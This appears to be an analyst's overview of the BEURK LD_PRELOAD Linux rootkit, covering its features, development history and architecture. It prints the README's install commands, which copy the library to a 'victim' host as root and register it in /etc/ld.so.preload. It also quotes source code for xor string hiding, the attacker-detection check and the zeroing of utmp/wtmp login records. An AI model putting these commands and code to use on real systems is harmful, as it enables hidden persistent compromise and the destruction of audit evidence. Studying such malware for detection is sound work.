[Introduction](#introduction)    
[Features](#features)    
[Community](#community)    
[Install process](#install)    
[Architecture](#architecture)    
[Notes](#notes)        
[Conclusion](#conclusion)    

## Introduction    

The BEURK (a recursive acronym for "BEURK Experimental Unix Root Kit") is an LD_PRELOAD rootkit by unix-thrust distributed at [https://github.com/unix-thrust/beurk](https://github.com/unix-thrust/beurk) Beurk is described by the developers as "..userland preload rootkit for GNU/Linux, heavily focused around anti-debugging and anti-detection.."

## Features    

Hide attacker files and directories
Realtime log cleanup (on utmp/wtmp)
Anti process and login detection
Bypass unhide, lsof, ps, ldd, netstat analysis
Furtive PTY backdoor client

## Community    

The project appears to have been quite active around 2016 and earlier but has perhaps stalled.    

## Install    

The suggested process from the README file is to:

Compile
    git clone https://github.com/unix-thrust/beurk.git
    cd beurk
    make
Install
    scp libselinux.so root@victim.com:/lib/
    ssh root@victim.com 'echo /lib/libselinux.so >> /etc/ld.so.preload'

## Architecture    

BEURK is organised like a proper software project (with tests and everything!) Although LD_PRELOAD userland rootkits are sometimes seen as a bit of a nonsense the developers of this one have gone to great lengths to ensure everything is done to a high standard.      

## Notes    

### Strings

Strings / "hidden literals" are scrambled with xor to try hide them in the binary. Beurk ships with a tool to generate these. 
```
/** re-xorify hidden literals.
 * hidden literals are all string literals used in the library
 * that are xorified before compilation in order to avoid
 * leaking strings.
 *
 * this function restores clear literals values, as they are
 * defined in BEURK's config file.
 */
static void     init_hidden_literals(void) {
    int         i;

    for (i = 0; i < NUM_LITERALS; i++) {
        xor(__hidden_literals[i]);
    }
}
```
### is_attacker
A check for a special environment variable that should be set in the process.
```
/** is_attacker() checks if the process is called by the attacker,
 * using a special environment variable that is defined in our
 * spawned shell.
 */

int is_attacker(void) {
    init();
    DEBUG(D_INFO, "called is_attacker()");
    static int attacker = -1;

    if (attacker != -1)
        return (attacker);

    if (getenv(HIDDEN_ENV_VAR)) {
        DEBUG(D_INFO, "This is the attacker.");
        attacker = 1;
    }
    else {
        DEBUG(D_INFO, "This isn't the attacker.");
        attacker = 0;
    }
    return (attacker);
}
```
### utmp/wtmp
Hiding login records from utmp/wtmp is achieved with this code: 
```
/** hide utmp/wtmp records
 *
 * read each record on file, searching for entries to hide.
 * such records are overidden with zeros.
 */
static void uwtmp_clean(STRUCT_UTMP *utmp_entry, const char *pty_name, int fd) {
    lseek(fd, 0, SEEK_SET);

    while (read(fd, utmp_entry, sizeof(*utmp_entry))) {
        if (!strncmp(utmp_entry->ut_line, pty_name, strlen(pty_name))) {
            memset(utmp_entry, 0, sizeof(*utmp_entry));
            lseek(fd, -(sizeof(*utmp_entry)), SEEK_CUR);
            write(fd, utmp_entry, sizeof(*utmp_entry));
        }
    }

    close(fd);
}


/** remove `pty_name` login records on utmp and wtmp files
 */
void    cleanup_login_records(const char *pty_name) {
    init();
    DEBUG(D_INFO, "called cleanup_login_records()");

    STRUCT_UTMP     utmp_entry;
    int             fd;

    fd = REAL_OPEN(_WTMP_FILE, O_RDWR);
    if (fd > 0)
        uwtmp_clean(&utmp_entry, pty_name, fd);

    fd = REAL_OPEN(_UTMP_FILE, O_RDWR);
    if (fd > 0)
        uwtmp_clean(&utmp_entry, pty_name, fd);
}
```
## Conclusion    

Beurk is quite a full featured LD_PRELOAD rootkit. Previously under very active development it appears to have stalled. Beurk distinguishes itself from many other rootkits by having a professional software development process with tests etc    
